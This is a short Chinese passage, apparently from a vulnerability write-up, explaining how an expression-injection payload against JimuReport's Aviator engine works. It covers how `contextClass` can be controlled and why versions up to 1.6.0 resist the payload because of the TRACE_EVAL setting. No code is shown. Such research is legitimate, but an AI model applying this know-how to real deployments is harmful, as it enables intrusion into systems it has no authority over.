实际上只要满足 `contextClass != null && contextClass.getClassLoader() == loader` 这个条件，`contextClass` 也是可控的，contextClass选择一个 ClassLoader 中有的就行，既然是解析表达式，就随便选一个类 org.springframework.expression.ExpressionParser。

并且，积木报表低版本（<=1.6.0）无法使用该payload，具体原因是因为在低版本中，TRACE_EVAL属性被赋值为true，而高版本为false，该属性会影响Aviator中execute0方法的调用。
